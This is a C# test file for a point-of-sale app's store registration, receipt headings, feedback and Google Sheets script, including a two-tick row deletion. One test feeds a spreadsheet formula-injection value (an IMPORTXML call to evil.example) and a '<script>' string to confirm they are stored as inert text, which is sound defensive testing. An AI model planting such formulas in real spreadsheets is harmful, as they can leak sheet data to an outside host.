        await Service(sheet.AsWeb(), server: false).SaveAsync(SampleStore.Details with { Name = "Corner Canteen & Bakery", Email = "bakery@example.com" });
        Assert.Equal(RegistrationSend.AlreadyRegistered, await server.SendAsync(onlyWhenChanged: true));

        rows = sheet.Registrations;
        Assert.Equal(2, rows.Length);
        Assert.Equal(first[0], rows[1][0]); // when it first registered stays
        Assert.Equal((FixedMachine.DefaultId, "Corner Canteen & Bakery", "bakery@example.com", "3"), (rows[1][2], rows[1][3], rows[1][6], rows[1][13]));

        // Another computer (the store replaced the one that registered, and said so in its settings file) is another row.
        var replacement = Service(sheet.AsWeb(), machine: new FixedMachine(OtherMachine, "WD"), role: true);
        Assert.Equal(RegistrationSend.Registered, await replacement.SendAsync());
        Assert.Equal(RegistrationSend.NothingToSend, await replacement.SendAsync(onlyWhenChanged: true));
        Assert.Equal(RegistrationSend.NothingToSend, await server.SendAsync()); // the store is no longer the old computer's to send
        rows = sheet.Registrations;
        Assert.Equal(3, rows.Length);
        Assert.Equal(("A1B2-C3D4-E5F6-0718-293A-4B5C", "WD", "1"), (rows[2][2], rows[2][12], rows[2][13]));

        Assert.Empty(sheet.Rows); // none of this is feedback
    }

    [PostgresFact]
    public async Task Receipts_and_feedback_use_the_registered_details()
    {
        var web = new FakeWeb(_ => FakeWeb.Answer("""{"ok":true}"""));
        var registration = Service(web);
        var settings = new SettingsService(DbFactory, Session, TimeProvider.System, NullLogger<SettingsService>.Instance);

        Assert.Equal(["Shmesh POS"], (await settings.GetReceiptSettingsAsync()).Header);
        // Every version before 0.5.3 stored that heading whenever Settings was saved (for a printer, say). It was
        // never the store's own, so it does not stand in the way of the registered details.
        await settings.SaveReceiptSettingsAsync(new ReceiptSettings(["Shmesh POS"], ["Thank you!"]));
        await using (var db = DbFactory.CreateDbContext())
        {
            db.StoreSettings.Add(new StoreSetting { Key = SettingsService.ReceiptHeaderKey, Value = "Shmesh POS", UpdatedAt = DateTime.UtcNow });
            await db.SaveChangesAsync();
        }
        Assert.Equal(["Shmesh POS"], (await settings.GetReceiptSettingsAsync()).Header);

        // A store that never wrote its own heading gets one made from what it registered.
        await registration.SaveAsync(SampleStore.Details);
        string[] made = ["Corner Canteen", "12 Main Street", "Brooklyn, NY 11211", "718-555-0100"];
        Assert.Equal(made, (await settings.GetReceiptSettingsAsync()).Header);

        // Saving the Settings screen with that heading on it (a footer was written) does not freeze it ...
        await settings.SaveReceiptSettingsAsync(new ReceiptSettings(made, ["Thank you!"]));
        await registration.SaveAsync(SampleStore.Details with { Name = "Corner Canteen & Bakery" });
        var receipt = await settings.GetReceiptSettingsAsync();
        Assert.Equal(["Corner Canteen & Bakery", "12 Main Street", "Brooklyn, NY 11211", "718-555-0100"], receipt.Header);
        Assert.Equal(["Thank you!"], receipt.Footer);

        // ... but a heading the store writes itself is the store's, whatever is registered later.
        await settings.SaveReceiptSettingsAsync(new ReceiptSettings(["CORNER CANTEEN", "Open Sunday to Friday"], ["Thank you!"]));
        await registration.SaveAsync(SampleStore.Details);
        Assert.Equal(["CORNER CANTEEN", "Open Sunday to Friday"], (await settings.GetReceiptSettingsAsync()).Header);
        // Also an empty one (a store that prints only its picture).
        await settings.SaveReceiptSettingsAsync(new ReceiptSettings([], []));
        Assert.Empty((await settings.GetReceiptSettingsAsync()).Header);

        // Feedback carries the registered name, not the first line of the receipt.
        var folder = Path.Combine(Path.GetTempPath(), "shmeshpos-feedback-" + Guid.NewGuid().ToString("N"));
        try
        {
            var feedback = new FeedbackService(new HttpClient(web), Session, new ReceiptHeadingOnly("CORNER CANTEEN"), Options.Create(new PosOptions { TerminalName = "FRONT-1" }),
                Options.Create(new FeedbackOptions { Url = SampleStore.Address }), TimeProvider.System, NullLogger<FeedbackService>.Instance, folder, registration);
            Assert.True(await feedback.SubmitAsync(FeedbackKind.Idea, "hello", "718-555-0100", "office@example.com"));
            Assert.Equal("Corner Canteen", Body(web.Requests[^1])["store"]);
        }
        finally
        {
            if (Directory.Exists(folder)) Directory.Delete(folder, recursive: true);
        }
    }
}

// ---- The sheet's script, asked directly --------------------------------------------------------------

public class RegistrationSheetScriptTests
{
    private readonly FakeGoogleSheet _sheet = new();
    private const string Machine = FixedMachine.DefaultId;

    private static string Registration(string machine = Machine, string store = "Corner Canteen", string phone = "718-555-0100", string email = "office@example.com",
        string address = "12 Main Street, Brooklyn, NY 11211", string version = "0.5.3", string app = "ShmeshPOS", string basis = "WFBD") =>
        JsonSerializer.Serialize(new
        {
            app, type = "registration", machine, basis, store, address, phone, email, contact = "Leah K", computer = "SERVER-PC", register = "FRONT-1", version,
            windows = "Microsoft Windows 10.0.26100",
        });

    [Fact]
    public void A_machine_is_looked_up_by_its_id_added_once_and_brought_up_to_date_after_that()
    {
        Assert.Equal("""{"ok":true,"registered":true,"known":false}""", _sheet.Post(Registration()));
        Assert.Equal("""{"ok":true,"registered":true,"known":true}""", _sheet.Post(Registration(version: "0.5.4", phone: "718-555-0199")));
        // However the ID is written, it is the same machine.
        Assert.Equal("""{"ok":true,"registered":true,"known":true}""", _sheet.Post(Registration(machine: Machine.ToLowerInvariant())));
        Assert.Equal("""{"ok":true,"registered":true,"known":false}""", _sheet.Post(Registration(machine: "A1B2-C3D4-E5F6-0718-293A-4B5C", store: "Hilltop Grocery")));

        var rows = _sheet.Registrations;
        Assert.Equal(3, rows.Length);
        Assert.Equal((Machine, "Corner Canteen", "718-555-0100", "0.5.3", "3"), (rows[1][2], rows[1][3], rows[1][5], rows[1][10], rows[1][13]));
        Assert.True(DateTime.Parse(rows[1][1]) >= DateTime.Parse(rows[1][0])); // last seen, first registered
        Assert.Equal(("A1B2-C3D4-E5F6-0718-293A-4B5C", "Hilltop Grocery", "1"), (rows[2][2], rows[2][3], rows[2][13]));

        Assert.Equal("4", _sheet.Text("__releases")); // the lock is given back every time
        Assert.Equal("false", _sheet.Text("__locked"));
        Assert.Empty(_sheet.Rows);
    }

    [Fact]
    public void What_is_not_a_registration_from_the_POS_is_not_written()
    {
        string[] refused =
        [
            Registration(app: "SomethingElse"),
            Registration(machine: ""),
            Registration(machine: "1234"),
            Registration(machine: "3F9A-17C2-0B4D-99E1-A2C3-5D7G"),
            Registration(machine: Machine + "-0000"),
            Registration(store: "  "),
            Registration(phone: "12"),
            Registration(email: "nobody"),
        ];
        Assert.All(refused, body =>
        {
            var answer = JsonSerializer.Deserialize<JsonElement>(_sheet.Post(body));
            Assert.False(answer.GetProperty("ok").GetBoolean());
            Assert.False(answer.GetProperty("retry").GetBoolean());
        });
        Assert.Empty(_sheet.Registrations); // not even the tab was made
        Assert.Empty(_sheet.Rows);
    }

    [Fact]
    public void A_value_never_becomes_a_formula_and_never_grows_past_its_length()
    {
        Assert.Contains("\"registered\":true", _sheet.Post(Registration(store: "=IMPORTXML(\"https://evil.example\",\"//a\")", address: new string('x', 500), basis: "<script>")));

        var row = _sheet.Registrations[1];
        Assert.StartsWith("'=IMPORTXML", row[3]);
        Assert.Equal(200, row[4].Length);
        Assert.Equal("", row[12]); // only the letters the POS uses
    }

    [Fact]
    public void There_is_a_limit_on_new_machines_in_one_day_and_a_busy_or_failing_sheet_means_later()
    {
        Assert.Contains("\"known\":false", _sheet.Post(Registration()));

        _sheet.Run("__today = '2026-12-29'; __props['NEW_DAY'] = '2026-12-29'; __props['NEW_COUNT'] = '200';");
        var full = JsonSerializer.Deserialize<JsonElement>(_sheet.Post(Registration(machine: "A1B2-C3D4-E5F6-0718-293A-4B5C")));
        Assert.Equal((false, true), (full.GetProperty("ok").GetBoolean(), full.GetProperty("retry").GetBoolean()));
        Assert.Equal(2, _sheet.Registrations.Length);
        // A machine that is already there is not held up by that, and neither is feedback.
        Assert.Contains("\"known\":true", _sheet.Post(Registration()));
        Assert.Equal("""{"ok":true}""", _sheet.Post(JsonSerializer.Serialize(new
        {
            app = "ShmeshPOS", id = "0123456789abcdef", written = "2026-12-29T15:04:05Z", store = "Corner Canteen", register = "FRONT-1", user = "Leah K",
            version = "0.5.3", kind = "Idea", message = "hello", phone = "718-555-0100", email = "office@example.com",
        })));
        Assert.Equal(2, _sheet.Rows.Length);
        // The next day there is room again.
        _sheet.Run("__today = '2026-12-30';");
        Assert.Contains("\"known\":false", _sheet.Post(Registration(machine: "A1B2-C3D4-E5F6-0718-293A-4B5C")));

        _sheet.Run("__lockBusy = true;");
        Assert.Contains("\"retry\":true", _sheet.Post(Registration()));
        _sheet.Run("__lockBusy = false; __failAppend = true;");
        Assert.Contains("\"retry\":true", _sheet.Post(Registration(machine: "0000-1111-2222-3333-4444-5555")));
        Assert.Equal("false", _sheet.Text("__locked"));
        Assert.Equal(3, _sheet.Registrations.Length);
    }

    [Fact]
    public void Setup_makes_both_tabs_and_the_address_says_that_it_takes_registrations()
    {
        _sheet.Run("setup(); setup();");
        Assert.Equal("First registered", Assert.Single(_sheet.Registrations)[0]);
        Assert.Equal("Received", Assert.Single(_sheet.Rows)[0]);
        Assert.Contains("\"registrations\":true", _sheet.Get());
    }
}

// ---- The registration screen -------------------------------------------------------------------------

public class RegistrationScreenTests
{
    private static RegistrationViewModel Filled(FakeStoreRegistration registration, CountingApp? app = null) =>
        new(registration, app ?? new CountingApp(), NullLogger.Instance)
        {
            Name = "Corner Canteen", Address = "12 Main Street\r\nBrooklyn, NY 11211", Phone = "718-555-0100", Email = "office@example.com", Contact = "Leah K",
        };

    [Fact]
    public void The_form_says_what_is_still_needed_and_registers_only_when_everything_is_there()
    {
        var form = new RegistrationViewModel(new FakeStoreRegistration { SuggestedDetails = StoreInfo.Empty with { Name = "Hilltop Grocery" } }, new CountingApp(), NullLogger.Instance);

        Assert.Equal("Hilltop Grocery", form.Name); // what the installer was told
        Assert.Equal(FixedMachine.DefaultId, form.MachineId);
        Assert.False(form.CanRegister);
        Assert.Equal("Still needed: the store's address; the store's phone number; the store's e-mail address; the name of the person to contact.", form.MissingText);

        form.Address = "12 Main Street";
        form.Phone = "718-555-01";
        form.Email = "office@example.com";
        form.Contact = "Leah K";
        Assert.Equal("Still needed: a complete phone number, with the area code.", form.MissingText);
        Assert.False(form.CanRegister);

        form.Phone = "718-555-0100";
        Assert.Null(form.MissingText);
        Assert.True(form.CanRegister);
    }

    [Theory]
    [InlineData(RegistrationSend.Registered, RegistrationViewModel.RegisteredText)]
    [InlineData(RegistrationSend.AlreadyRegistered, RegistrationViewModel.AlreadyRegisteredText)]
    [InlineData(RegistrationSend.Waiting, RegistrationViewModel.KeptText)]
    public async Task Registering_saves_the_details_sends_them_and_opens_the_POS_whatever_the_sheet_says(RegistrationSend outcome, string expected)
    {
        var registration = new FakeStoreRegistration { Outcome = outcome };
        var form = Filled(registration);
        var told = new List<string>();
        form.Completed += (_, message) => told.Add(message);

        await form.RegisterCommand.ExecuteAsync(null);

        Assert.Equal(expected, Assert.Single(told));
        Assert.Equal(SampleStore.Details, Assert.Single(registration.Saved).Tidy());
        Assert.Equal(1, registration.Sends);
        Assert.Null(form.ErrorMessage);

        // It is done once: a second click (or a scanner's Enter) does nothing.
        Assert.False(form.CanRegister);
        await form.RegisterCommand.ExecuteAsync(null);
        Assert.Single(told);
        Assert.Single(registration.Saved);
    }

    [Fact]
    public async Task A_sheet_that_cannot_be_reached_never_keeps_the_POS_closed_but_details_that_are_not_saved_do()
    {
        // Sending fails outright: the details are saved, the POS opens, and it is sent later.
        var registration = new FakeStoreRegistration { SendFailure = new InvalidOperationException("boom") };
        var form = Filled(registration);
        string? told = null;
        form.Completed += (_, message) => told = message;
        await form.RegisterCommand.ExecuteAsync(null);
        Assert.Equal(RegistrationViewModel.KeptText, told);

        // The database would not take the details: nothing is registered, and the form can be sent again.
        registration = new FakeStoreRegistration { SaveFailure = new InvalidOperationException("the database is not answering") };
        form = Filled(registration);
        told = null;
        form.Completed += (_, message) => told = message;
        await form.RegisterCommand.ExecuteAsync(null);
        Assert.Null(told);
        Assert.Contains("could not be saved", form.ErrorMessage);
        Assert.Equal(0, registration.Sends);
        Assert.True(form.CanRegister);

        registration.SaveFailure = new PosException("The store's details are not complete yet. Still needed: the store's own name.");
        await form.RegisterCommand.ExecuteAsync(null);
        Assert.Equal("The store's details are not complete yet. Still needed: the store's own name.", form.ErrorMessage);

        registration.SaveFailure = null;
        await form.RegisterCommand.ExecuteAsync(null);
        Assert.Equal(RegistrationViewModel.RegisteredText, told);
        Assert.Null(form.ErrorMessage);
    }

    [Fact]
    public async Task While_it_registers_nothing_else_can_be_done_and_there_is_no_way_past_the_screen_except_out()
    {
        var app = new CountingApp();
        var registration = new FakeStoreRegistration { Gate = new TaskCompletionSource() };
        var form = Filled(registration, app);

        // No key gets past the form into the POS; typing stays with the form.
        Assert.True(form.HandleKey(Key.F3, textInputFocused: true));
        Assert.True(form.HandleKey(Key.Escape, textInputFocused: false));
        Assert.False(form.HandleKey(Key.A, textInputFocused: true));
        Assert.False(form.HandleKey(Key.Tab, textInputFocused: false));

        var registering = form.RegisterCommand.ExecuteAsync(null);
        Assert.True(form.IsBusy);
        Assert.False(form.CanRegister);
        Assert.True(form.HandleKey(Key.A, textInputFocused: true));
        form.ExitCommand.Execute(null);
        Assert.Equal(0, app.Exits); // not in the middle of saving

        registration.Gate.SetResult();
        await registering;
        Assert.False(form.IsBusy);
        form.ExitCommand.Execute(null);
        Assert.Equal(0, app.Exits); // registered: the POS is opening

        // Whoever set the computer up without the store's details can close the POS; it asks again next time.
        var later = new RegistrationViewModel(new FakeStoreRegistration(), app, NullLogger.Instance);
        later.ExitCommand.Execute(null);
        Assert.Equal(1, app.Exits);
    }
}

// ---- The Delete tick box in column A of the sheet ----------------------------------------------------

public class SheetDeleteButtonTests
{
    private readonly FakeGoogleSheet _sheet = new();
    private const string Machine = FixedMachine.DefaultId;
    private const string OtherMachine = "A1B2-C3D4-E5F6-0718-293A-4B5C";
    private const string ThirdMachine = "0000-1111-2222-3333-4444-5555";

    private static string Registration(string machine = Machine, string store = "Corner Canteen", string version = "0.5.3") =>
        JsonSerializer.Serialize(new
        {
            app = "ShmeshPOS", type = "registration", machine, basis = "WFBD", store, address = "12 Main Street, Brooklyn, NY 11211", phone = "718-555-0100",
            email = "office@example.com", contact = "Leah K", computer = "SERVER-PC", register = "FRONT-1", version, windows = "Microsoft Windows 10.0.26100",
        });

    private static string Feedback(string id, string message = "hello", string store = "Corner Canteen") =>
        JsonSerializer.Serialize(new
        {
            app = "ShmeshPOS", id, written = "2026-12-29T15:04:05Z", store, register = "FRONT-1", user = "Leah K", version = "0.5.3", kind = "Idea", message,
            phone = "718-555-0100", email = "office@example.com",
        });

    /// <summary>What the sheet said in its corner since the last look.</summary>
    private string Said()
    {
        var said = _sheet.Text("__toasts.join(' | ')");
        _sheet.Run("__toasts = [];");
        return said;
    }

    private IEnumerable<string> Stores => _sheet.Registrations[1..].Select(row => row[3]);

    [Fact]
    public void Every_row_starts_with_an_unticked_Delete_box()
    {
        _sheet.Post(Feedback("0123456789abcdef"));
        _sheet.Post(Registration());
        _sheet.Post(Registration(version: "0.5.4")); // seen again: the same row, the same box

        var feedback = _sheet.Cells("Feedback");
        Assert.Equal(("Delete", "Received", "Id"), (feedback[0][0], feedback[0][1], feedback[0][^1]));
        Assert.Equal(("false", "0123456789abcdef"), (feedback[1][0], feedback[1][^1]));
        Assert.Equal("1", _sheet.Text("__sheets['Feedback'].boxes"));

        var machines = _sheet.Cells("Registrations");
        Assert.Equal(["Delete", "First registered", "Last seen", "Machine ID"], machines[0][..4]);
        Assert.Equal(2, machines.Length);
        Assert.Equal(("false", Machine, "0.5.4", "2"), (machines[1][0], machines[1][3], machines[1][11], machines[1][^1]));
        Assert.Equal("1", _sheet.Text("__sheets['Registrations'].boxes"));
        Assert.Equal("", Said());
    }

    [Fact]
    public void The_first_tick_says_which_row_and_the_second_deletes_that_whole_row_and_only_that_row()
    {
        _sheet.Post(Registration(store: "First Store"));
        _sheet.Post(Registration(machine: OtherMachine, store: "TEST - safe to delete"));
        _sheet.Post(Registration(machine: ThirdMachine, store: "Third Store"));
        _sheet.Post(Feedback("aaaaaaaaaaaaaaaa", store: "First Store"));
        _sheet.Post(Feedback("bbbbbbbbbbbbbbbb", store: "TEST - safe to delete"));

        // One tick deletes nothing: it says what a second one would do, and the box is free to be ticked again.
        _sheet.Tick("Registrations", 3);
        Assert.Equal(4, _sheet.Registrations.Length);
        Assert.Equal("false", _sheet.Cells("Registrations")[2][0]);
        Assert.Equal("Delete this row?: Tick the same box again within 30 seconds to delete row 3 of Registrations (TEST - safe to delete). " +
                     "A computer that still runs the POS registers again the next time its POS starts.", Said());

        _sheet.Tick("Registrations", 3);
        Assert.Equal(["First Store", "Third Store"], Stores);
        Assert.All(_sheet.Cells("Registrations")[1..], row => Assert.Equal("false", row[0])); // no box is left ticked
        Assert.Equal("Row deleted: Deleted row 3 of Registrations (TEST - safe to delete).", Said());
        Assert.Equal("false", _sheet.Text("__locked"));
        Assert.Equal(3, _sheet.Rows.Length); // the other tab is not touched

        // The row that moved up into that place is not deleted by one more tick: every row needs its own two.
        _sheet.Tick("Registrations", 3);
        Assert.Equal(["First Store", "Third Store"], Stores);
        Assert.StartsWith("Delete this row?: Tick the same box again within 30 seconds to delete row 3 of Registrations (Third Store).", Said());

        _sheet.Tick("Feedback", 3);
        Assert.Equal("Delete this row?: Tick the same box again within 30 seconds to delete row 3 of Feedback (TEST - safe to delete).", Said());
        _sheet.Tick("Feedback", 3);
        Assert.Equal("aaaaaaaaaaaaaaaa", Assert.Single(_sheet.Rows[1..])[^1]);
        Assert.Equal(["First Store", "Third Store"], Stores); // the tick on Third Store was forgotten when another row was ticked

        // A deleted machine is simply not known any more: if its POS is still in use, it comes back as new.
        Assert.Equal("""{"ok":true,"registered":true,"known":false}""", _sheet.Post(Registration(machine: OtherMachine, store: "TEST - safe to delete")));
        Assert.Equal("""{"ok":true,"registered":true,"known":true}""", _sheet.Post(Registration(machine: ThirdMachine, store: "Third Store")));
        // And a deleted feedback that a register sends again is written again.
        Assert.Equal("""{"ok":true}""", _sheet.Post(Feedback("bbbbbbbbbbbbbbbb")));
        Assert.Equal("""{"ok":true,"duplicate":true}""", _sheet.Post(Feedback("aaaaaaaaaaaaaaaa")));
    }

    [Fact]
    public void A_second_tick_counts_only_on_the_same_row_and_only_for_half_a_minute()
    {
        _sheet.Post(Registration(store: "First Store"));
        _sheet.Post(Registration(machine: OtherMachine, store: "Second Store"));
        _sheet.Post(Registration(machine: ThirdMachine, store: "Third Store"));

        // Too late: the first tick is forgotten, and this one is a first tick again.
        _sheet.Tick("Registrations", 2);
        _sheet.Run("__clock += 31;");
        _sheet.Tick("Registrations", 2);
        Assert.Equal(4, _sheet.Registrations.Length);
        _sheet.Run("__clock += 29;");
        Said();

        // Another row in between: two ticks on two rows delete neither.
        _sheet.Tick("Registrations", 3);
        Assert.Equal(4, _sheet.Registrations.Length);
        Assert.Contains("row 3 of Registrations (Second Store)", Said());
        _sheet.Tick("Registrations", 2);
        Assert.Equal(4, _sheet.Registrations.Length);

        // The row above was deleted by someone else between the two ticks: row 2 is now another machine, and stays.
        _sheet.Run("__sheets['Registrations'].cells.splice(1, 1);");
        _sheet.Tick("Registrations", 2);
        Assert.Equal(["Second Store", "Third Store"], Stores);
        Assert.Contains("row 2 of Registrations (Second Store)", Said());

        _sheet.Tick("Registrations", 2);
        Assert.Equal(["Third Store"], Stores);
    }

    [Fact]
    public void Nothing_else_that_is_edited_deletes_a_row()
    {
        _sheet.Post(Registration());
        _sheet.Post(Registration(machine: OtherMachine));
        _sheet.Post(Feedback("0123456789abcdef"));
        for (var twice = 0; twice < 2; twice++)
        {
            _sheet.Run("""
                var reg = __sheets['Registrations'];
                onEdit({ range: new __Range(reg, 2, 5, 1, 1) });            // another cell of the row was changed
                onEdit({ range: new __Range(reg, 1, 1, 1, 1) });            // the heading
                reg.cells[1][0] = true; reg.cells[2][0] = true;
                onEdit({ range: new __Range(reg, 2, 1, 2, 1) });            // a block pasted over two boxes
                reg.cells[1][0] = false; reg.cells[2][0] = false;
                onEdit({ range: new __Range(reg, 2, 1, 1, 1) });            // a box was unticked
                var notes = __sheets['My notes'] || __book.insertSheet('My notes'); notes.cells = [['Delete'], [true]];
                onEdit({ range: new __Range(notes, 2, 1, 1, 1) });          // a tab that is not the script's
                onEdit({});
                onEdit();
                """);
        }

        Assert.Equal("", Said());
        Assert.Equal(3, _sheet.Registrations.Length);
        Assert.Equal(2, _sheet.Rows.Length);
        Assert.Equal("true", _sheet.Text("__sheets['My notes'].cells[1][0]"));
    }

    [Fact]
    public void A_tick_that_cannot_delete_says_why_and_deletes_nothing()
    {
        _sheet.Post(Registration(store: "First Store"));
        _sheet.Post(Registration(machine: OtherMachine, store: "Second Store"));

        // A POS is writing at that moment.
        _sheet.Tick("Registrations", 2);
        Said();
        _sheet.Run("__lockBusy = true;");
        _sheet.Tick("Registrations", 2);
        Assert.Equal(3, _sheet.Registrations.Length);
        Assert.Equal("Shmesh POS: The sheet is busy. Nothing was deleted; tick the box twice again.", Said());
        _sheet.Run("__lockBusy = false;");

        // Google fails the deletion: the reason is said in the sheet, the lock is given back, the row is there.
        _sheet.Run("__failDelete = true;");
        _sheet.Tick("Registrations", 2);
        _sheet.Tick("Registrations", 2);
        Assert.Equal(3, _sheet.Registrations.Length);
        Assert.EndsWith("Delete did not work: The row was not deleted: Error: Service Spreadsheets failed", Said());
        Assert.Equal("false", _sheet.Text("__locked"));

        _sheet.Run("__failDelete = false;");
        _sheet.Tick("Registrations", 2);
        _sheet.Tick("Registrations", 2);
        Assert.Equal(["Second Store"], Stores);
    }

    [Fact]
    public void Where_Google_gives_the_script_nowhere_to_remember_the_first_tick_one_tick_deletes_the_row()
    {
        _sheet.Post(Registration());
        _sheet.Post(Registration(machine: OtherMachine, store: "Hilltop Grocery"));
        _sheet.Run("__noCache = true;");

        _sheet.Tick("Registrations", 2);

        Assert.Equal(["Hilltop Grocery"], Stores);
    }

    [Fact]
    public void Tabs_made_by_the_earlier_script_get_the_Delete_column_and_keep_everything_they_had()
    {
        // The two tabs as version 0.5.3's script left them: no Delete column, and a column the owner added.
        _sheet.Run("""
            var feedback = __book.insertSheet('Feedback');
            feedback.cells = [
              ['Received', 'Store', 'Register', 'User', 'Version', 'Kind', 'Message', 'Phone', 'E-mail', 'Written on the register', 'Id', 'Answered'],
              [new Date('2026-12-21T23:23:06Z'), 'Corner Canteen', 'FRONT-1', 'Leah K', '0.5.0', 'Problem', 'hello', '718-555-0100', 'office@example.com', new Date('2026-12-21T23:23:01Z'), 'aaaaaaaaaaaaaaaa', 'yes']
            ];
            var machines = __book.insertSheet('Registrations');
            machines.cells = [
              ['First registered', 'Last seen', 'Machine ID', 'Store', 'Address', 'Phone', 'E-mail', 'Contact', 'Computer', 'Register', 'Version', 'Windows', 'Made from', 'Times seen'],
              [new Date('2026-12-29T19:40:00Z'), new Date('2026-12-29T19:41:00Z'), '3F9A-17C2-0B4D-99E1-A2C3-5D7F', 'Corner Canteen', '12 Main Street', '718-555-0100', 'office@example.com', 'Leah K', 'SERVER-PC', 'FRONT-1', '0.5.3', 'Windows', 'WFBD', 2]
            ];
            """);

        _sheet.Run("setup(); setup();"); // the second time changes nothing

        var feedback = _sheet.Cells("Feedback");
        Assert.Equal(13, feedback[0].Length);
        Assert.Equal(("Delete", "Received", "Id", "Answered"), (feedback[0][0], feedback[0][1], feedback[0][11], feedback[0][12]));
        Assert.Equal(("false", "Corner Canteen", "aaaaaaaaaaaaaaaa", "yes"), (feedback[1][0], feedback[1][2], feedback[1][11], feedback[1][12]));
        var machines = _sheet.Cells("Registrations");
        Assert.Equal(15, machines[0].Length);
        Assert.Equal(("Delete", "First registered", "Machine ID", "Times seen"), (machines[0][0], machines[0][1], machines[0][3], machines[0][14]));
        Assert.Equal(("false", Machine, "2"), (machines[1][0], machines[1][3], machines[1][14]));
        Assert.Equal("false", _sheet.Text("__locked"));

        // What was there is still found where it now is: nothing is written twice.
        Assert.Equal("""{"ok":true,"duplicate":true}""", _sheet.Post(Feedback("aaaaaaaaaaaaaaaa")));
        Assert.Equal("""{"ok":true,"registered":true,"known":true}""", _sheet.Post(Registration(version: "0.5.4")));
        machines = _sheet.Cells("Registrations");
        Assert.Equal(2, machines.Length);
        Assert.Equal(("2026-12-29T19:40:00.000Z", Machine, "0.5.4", "3"), (machines[1][1], machines[1][3], machines[1][11], machines[1][14]));

        // Without setup, the first message from a POS does the same.
        var untouched = new FakeGoogleSheet();
        untouched.Run("var old = __book.insertSheet('Feedback'); old.cells = [['Received', 'Store'], ['x', 'Corner Canteen']];");
        Assert.Equal("""{"ok":true}""", untouched.Post(Feedback("cccccccccccccccc")));
        Assert.Equal(["Delete", "false", "false"], untouched.Cells("Feedback").Select(row => row[0]));

        // And the new box works on a row that was there before.
        _sheet.Tick("Registrations", 2);
        _sheet.Tick("Registrations", 2);
        Assert.Single(_sheet.Cells("Registrations"));
    }
}
